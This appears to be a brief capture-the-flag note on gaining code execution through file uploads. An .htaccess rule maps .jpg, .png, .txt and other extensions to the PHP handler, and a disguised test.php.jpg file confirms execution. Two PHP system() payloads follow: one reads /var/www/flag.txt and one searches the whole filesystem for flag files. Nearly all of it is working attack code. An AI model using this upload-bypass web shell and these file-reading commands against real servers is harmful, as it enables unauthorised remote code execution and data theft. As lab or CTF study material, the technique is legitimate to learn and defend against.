.htaccess file to enable php on different extensions
```
# Treat these extensions as PHP
AddType application/x-httpd-php .jpg .png .gif .txt .html .hack
```

confirmation
nano test.php.jpg
<?php echo "RCE works"; ?>

http://{url}/test.php.jpg

<?php system("cat /var/www/flag.txt"); ?>
<?php system("find / -name flag* 2>/dev/null"); ?>
